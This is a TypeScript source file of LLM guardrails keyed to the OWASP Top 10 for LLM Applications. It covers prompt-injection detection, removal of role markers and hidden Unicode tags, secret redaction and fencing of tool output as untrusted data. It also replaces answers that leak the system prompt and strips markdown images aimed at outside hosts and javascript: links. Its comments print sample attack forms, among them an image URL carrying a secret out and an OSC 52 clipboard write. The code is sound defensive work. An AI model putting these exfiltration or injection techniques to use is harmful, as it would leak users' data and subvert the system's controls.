import { AILimitError, AIGuardrailError } from "tenshi/ai/AIErrors";
import { AIChatRequest, AIMessage } from "tenshi/ai/AITypes";
import { redactSensitive } from "tenshi/ai/guardrails/SensitiveData";
import { claimsApproval, detectInjection, fenceUntrusted, hasFencedData, UNTRUSTED_NOTICE, withoutFencedData, withoutInvisible } from "tenshi/ai/guardrails/UntrustedContent";
import { Guardrail, GuardrailContext, GuardrailFinding } from "tenshi/ai/guardrails/GuardrailTypes";
import { translate } from "tenshi/i18n/Texts";
import { isSupportedLanguage } from "tenshi/i18n/Languages";

/*
    The guardrails that come with Tenshi, each one for an entry of the OWASP Top 10 for LLM
    Applications (2026). All of them are on by default (AI.GUARDRAILS); the order below is the order
    they run in. The ones of a design rule instead of a step (LLM04, LLM05, LLM09, LLM07) are in the
    table of tenshi/ai/guardrails/Guardrails.ts.
*/

/** The text an answer that repeats the system prompt becomes (LLM08), in English. */
export const SYSTEM_PROMPT_REFUSAL = "I can't share my instructions.";

/** 3.1.21: the same in [language] (the language of the person of the call; English when it has none). */
export function systemPromptRefusal(language: string | null | undefined): string {
    return isSupportedLanguage(language) ? translate(language, "ai", "refusal.systemPrompt") || SYSTEM_PROMPT_REFUSAL : SYSTEM_PROMPT_REFUSAL;
}

function finding(context: GuardrailContext, item: GuardrailFinding): void {
    context.findings.push(item);
}

/** The request with [change] applied to the content of its messages of [roles]. */
function mapMessages(request: AIChatRequest, roles: AIMessage["role"][], change: (content: string, message: AIMessage) => string): AIChatRequest {
    return { ...request, messages: request.messages.map(message => (roles.includes(message.role) ? { ...message, content: change(message.content, message) } : message)) };
}

/** LLM06, unbounded consumption: max_tokens lowered to AI.LIMITS.MAX_OUTPUT_TOKENS, at most AI.LIMITS.MAX_MESSAGES messages. */
export const consumptionGuard: Guardrail = {
    name: "consumption",
    risks: ["LLM06"],
    isOn: (settings) => settings.CONSUMPTION.ENABLED,
    input(request, context) {
        if (request.messages.length > context.limits.MAX_MESSAGES) {
            throw new AILimitError(`The request has ${request.messages.length} messages; the limit is ${context.limits.MAX_MESSAGES} (AI.LIMITS.MAX_MESSAGES).`);
        }
        const asked = request.maxTokens ?? context.defaultMaxTokens;
        if (asked !== null && asked !== undefined && asked > context.limits.MAX_OUTPUT_TOKENS) {
            finding(context, { guard: "consumption", risk: "LLM06", stage: "input", action: "limited", detail: `max_tokens ${asked} -> ${context.limits.MAX_OUTPUT_TOKENS}` });
            return { ...request, maxTokens: context.limits.MAX_OUTPUT_TOKENS };
        }
        return request;
    },
};

/**
 * LLM01, direct prompt injection: what the user wrote (its messages, outside the fenced data) is
 * checked for the usual attacks; MODE "block" refuses the call before anything is sent, "flag" only
 * records it. The role markers of chat models are always removed from the messages of the user, and so are
 * the characters a reader does not see (3.2.5: the tags of Unicode hide whole sentences, "ASCII smuggling").
 */
export const promptInjectionGuard: Guardrail = {
    name: "prompt_injection",
    risks: ["LLM01"],
    isOn: (settings) => settings.PROMPT_INJECTION.ENABLED,
    input(request, context) {
        const found = new Set<string>();
        for (const message of request.messages.filter(item => item.role === "user")) {
            detectInjection(withoutFencedData(message.content)).forEach(name => found.add(name));
        }
        if (found.size > 0) {
            const detail = [...found].join(",");
            if (context.settings.PROMPT_INJECTION.MODE === "block") {
                finding(context, { guard: "prompt_injection", risk: "LLM01", stage: "input", action: "blocked", detail });
                throw new AIGuardrailError("prompt_injection", "LLM01",
                    "The message was refused: it tries to change the instructions of the assistant (prompt injection).");
            }
            finding(context, { guard: "prompt_injection", risk: "LLM01", stage: "input", action: "flagged", detail });
        }
        let removed = false;
        let hidden = false;
        const cleaned = mapMessages(request, ["user"], (content) => {
            const visible = withoutInvisible(content);
            hidden = hidden || visible !== content;
            const next = visible.replace(/<\|[^|<>\n]{0,40}\|>|\[\/?INST\]|<<\/?SYS>>/gi, "");
            removed = removed || next !== visible;
            return next;
        });
        if (hidden) finding(context, { guard: "prompt_injection", risk: "LLM01", stage: "input", action: "removed", detail: "invisible" });
        if (removed) finding(context, { guard: "prompt_injection", risk: "LLM01", stage: "input", action: "removed", detail: "role_markers" });
        return cleaned;
    },
};

/**
 * LLM02, sensitive information disclosure: secrets (and, with PII, e-mails and phones) are removed from
 * what the user and the tools send to the model (INPUT) and from what the model answers (OUTPUT).
 */
export const sensitiveDataGuard: Guardrail = {
    name: "sensitive_data",
    risks: ["LLM02"],
    isOn: (settings) => settings.SENSITIVE_DATA.ENABLED,
    input(request, context) {
        if (!context.settings.SENSITIVE_DATA.INPUT) return request;
        const kinds = new Set<string>();
        const redacted = mapMessages(request, ["user", "tool"], (content) => {
            const result = redactSensitive(content, { pii: context.settings.SENSITIVE_DATA.PII });
            result.kinds.forEach(kind => kinds.add(kind));
            return result.text;
        });
        if (kinds.size > 0) finding(context, { guard: "sensitive_data", risk: "LLM02", stage: "input", action: "redacted", detail: [...kinds].join(",") });
        return redacted;
    },
    output(result, _request, context) {
        if (!context.settings.SENSITIVE_DATA.OUTPUT) return result;
        const redacted = redactSensitive(result.text, { pii: context.settings.SENSITIVE_DATA.PII });
        if (redacted.kinds.length === 0) return result;
        finding(context, { guard: "sensitive_data", risk: "LLM02", stage: "output", action: "redacted", detail: redacted.kinds.join(",") });
        return { ...result, text: redacted.text };
    },
};

/**
 * LLM01 (indirect) and LLM09: a tool result goes to the model fenced as data (fenceUntrusted), and a
 * request that carries fenced data gets UNTRUSTED_NOTICE in its system prompt. A result with an
 * injection inside is flagged: the tool loop then asks a person before any tool with side effects.
 */
export const untrustedContentGuard: Guardrail = {
    name: "untrusted_content",
    risks: ["LLM01", "LLM09"],
    isOn: (settings) => settings.UNTRUSTED_CONTENT.ENABLED,
    input(request) {
        const carries = request.messages.some(message => hasFencedData(message.content));
        if (!carries || (request.system ?? "").includes(UNTRUSTED_NOTICE)) return request;
        return { ...request, system: [request.system ?? "", UNTRUSTED_NOTICE].filter(part => part !== "").join("\n\n") };
    },
    toolResult(text, call, context) {
        const found = [...detectInjection(text), ...(claimsApproval(text) ? ["self_approval"] : [])];
        if (found.length > 0) {
            finding(context, { guard: "untrusted_content", risk: "LLM01", stage: "tool_result", action: "flagged", detail: `${call.name}:${found.join(",")}` });
        }
        return fenceUntrusted(text, `tool:${call.name}`);
    },
};

/** The words of a text, lower case, for the comparison of LLM08. */
function wordsOf(text: string): string[] {
    return String(text ?? "").toLowerCase().normalize("NFKC").match(/[\p{L}\p{N}]+/gu) ?? [];
}

/** The facts the memory adds to the system prompt (AIMemoryText.memoryBlock; a fact cannot close the block). */
const PERSON_MEMORY = /<person_memory>[\s\S]*?<\/person_memory>/g;

/**
 * LLM08, system prompt leakage: an answer that repeats MIN_WORDS words in a row of the system prompt
 * (its own notice aside) is replaced by the refusal in the language of the call (3.1.21). Keep secrets out of prompts anyway: the
 * registry refuses a template that holds one. Phase 4: what the memory keeps of the person goes in the system prompt too, and it is
 * theirs: "what do you remember about me?" is answered with its own words.
 */
export const systemPromptLeakGuard: Guardrail = {
    name: "system_prompt_leak",
    risks: ["LLM08"],
    isOn: (settings) => settings.SYSTEM_PROMPT_LEAK.ENABLED,
    output(result, request, context) {
        const size = context.settings.SYSTEM_PROMPT_LEAK.MIN_WORDS;
        const system = wordsOf((request.system ?? "").replace(UNTRUSTED_NOTICE, " ").replace(PERSON_MEMORY, " "));
        if (system.length < size || result.text === "") return result;
        const windows = new Set<string>();
        for (let i = 0; i + size <= system.length; i++) windows.add(system.slice(i, i + size).join(" "));
        const answer = wordsOf(result.text);
        for (let i = 0; i + size <= answer.length; i++) {
            if (windows.has(answer.slice(i, i + size).join(" "))) {
                finding(context, { guard: "system_prompt_leak", risk: "LLM08", stage: "output", action: "replaced", detail: `${size} words of the system prompt` });
                return { ...result, text: systemPromptRefusal(context.call.language), toolCalls: [] };
            }
        }
        return result;
    },
};

/** The host of a link (lower case), or null when it is not an absolute http(s) address. */
function hostOf(url: string): string | null {
    const match = /^https?:\/\/([^/?#:\s]+)/i.exec(url.trim());
    return match ? match[1].toLowerCase() : null;
}

function allowedHost(host: string, allowed: string[]): boolean {
    return allowed.some(item => host === item || host.endsWith(`.${item}`));
}

/** Whether loading [url] as an image would reach a host that is not allowed (or run code): relative addresses stay. */
function sendsDataOut(url: string, allowed: string[]): boolean {
    const value = url.trim();
    if (/^(?:data|javascript|vbscript):/i.test(value) || value.startsWith("//")) return true;
    const host = hostOf(value);
    return host !== null && !allowedHost(host, allowed);
}

/** The invisible characters removed from an answer: zero width, the marks of direction and (3.2.5) the tags of Unicode. */
const INVISIBLE_IN_ANSWERS = /[\u200B-\u200F\u202A-\u202E\u2066-\u2069]|[\u{E0000}-\u{E007F}]/gu;

/** The escapes of a terminal (CSI, OSC and the short ones) and the control characters, but the tab and the line breaks. */
// eslint-disable-next-line no-control-regex
const TERMINAL_CONTROL = /\u001b\[[0-?]*[ -/]*[@-~]|\u001b\][^\u0007\u001b\n]*(?:\u0007|\u001b\\)?|\u001b[@-_]?|[\u0000-\u0008\u000b\u000c\u000e-\u001f\u007f-\u009f]/g;

/**
 * LLM10, improper output handling: the answer is data for the code, not trusted markup. Images to
 * other hosts (a way to send data out: ![](https://x/?q=<secret>)) and links with javascript:, data: or
 * vbscript: are removed, and so are the invisible characters that hide text and (3.2.5) the control
 * characters of a terminal (colors, a title, a write to the clipboard: OSC 52), for the answers that
 * reach a log or a console. Escape it before showing it as HTML (escapeHtml), and validate it with a
 * schema before using it as data (structured output).
 */
export const outputHandlingGuard: Guardrail = {
    name: "output_handling",
    risks: ["LLM10"],
    isOn: (settings) => settings.OUTPUT_HANDLING.ENABLED,
    output(result, _request, context) {
        const allowed = context.settings.OUTPUT_HANDLING.ALLOWED_LINK_HOSTS;
        const removed: string[] = [];
        let text = result.text
            // Markdown images: only relative ones or of an allowed host stay
            .replace(/!\[([^\]\n]{0,200})\]\(\s*<?([^)\s>]+)>?(?:\s+"[^"\n]*")?\s*\)/g, (whole, _alt: string, url: string) => {
                if (!sendsDataOut(url, allowed)) return whole;
                removed.push("image");
                return "[image removed]";
            })
            // HTML images, the same way
            .replace(/<img\b[^>]*\bsrc\s*=\s*["']?([^"'\s>]+)[^>]*>/gi, (whole, url: string) => {
                if (!sendsDataOut(url, allowed)) return whole;
                removed.push("image");
                return "[image removed]";
            })
            // Links that run code (one level of parentheses inside: javascript:alert(1))
            .replace(/\[([^\]\n]{0,200})\]\(\s*(?:javascript|data|vbscript):(?:[^()\s]|\([^()]*\))*\)/gi, (_whole, label: string) => {
                removed.push("script_link");
                return label;
            })
            .replace(/\bhref\s*=\s*["']?\s*(?:javascript|vbscript|data):[^"'\s>]*["']?/gi, () => {
                removed.push("script_link");
                return 'href="#"';
            });
        const visible = text.replace(INVISIBLE_IN_ANSWERS, "");
        if (visible !== text) removed.push("invisible");
        const plain = visible.replace(TERMINAL_CONTROL, "");
        if (plain !== visible) removed.push("control");
        text = plain;
        if (removed.length === 0) return result;
        finding(context, { guard: "output_handling", risk: "LLM10", stage: "output", action: "removed", detail: [...new Set(removed)].join(",") });
        return { ...result, text };
    },
};

/**
 * LLM03, excessive agency: a tool with a permission (AITool.permission) runs only when the user of the
 * call has it (AIToolContext.can), and one tool runs at most MAX_CALLS_PER_TOOL times in one loop. The
 * tools with side effects also wait for a person (tools/ToolLoop.ts).
 */
export const toolPolicyGuard: Guardrail = {
    name: "tool_policy",
    risks: ["LLM03"],
    isOn: (settings) => settings.TOOL_POLICY.ENABLED,
    async toolCall(call, tool, context) {
        if (tool.permission) {
            const allowed = context.call.can ? await context.call.can(tool.permission) : false;
            if (!allowed) {
                finding(context, { guard: "tool_policy", risk: "LLM03", stage: "tool_call", action: "refused", detail: `${call.name}: ${tool.permission}` });
                return `ERROR: the user of this conversation does not have the permission "${tool.permission}" that the tool "${call.name}" needs. Do not try it again.`;
            }
        }
        const max = context.settings.TOOL_POLICY.MAX_CALLS_PER_TOOL;
        const used = context.previous.filter(record => record.call.name === call.name && (record.status === "ok" || record.status === "failed")).length;
        if (used >= max) {
            finding(context, { guard: "tool_policy", risk: "LLM03", stage: "tool_call", action: "refused", detail: `${call.name}: ${max} calls` });
            return `ERROR: the tool "${call.name}" already ran ${used} times in this conversation (the limit is ${max}). Answer with what you have.`;
        }
        return null;
    },
};

/** Text that will be shown as HTML: & < > " ' as entities (LLM10: never put an answer in a page as it is). */
export function escapeHtml(text: string): string {
    return String(text ?? "").replace(/&/g, "&amp;").replace(/</g, "&lt;").replace(/>/g, "&gt;").replace(/"/g, "&quot;").replace(/'/g, "&#39;");
}

/** The guardrails of Tenshi in the order they run. */
export const BUILT_IN_GUARDRAILS: ReadonlyArray<Guardrail> = Object.freeze([
    consumptionGuard, promptInjectionGuard, sensitiveDataGuard, untrustedContentGuard, systemPromptLeakGuard, outputHandlingGuard, toolPolicyGuard,
]);
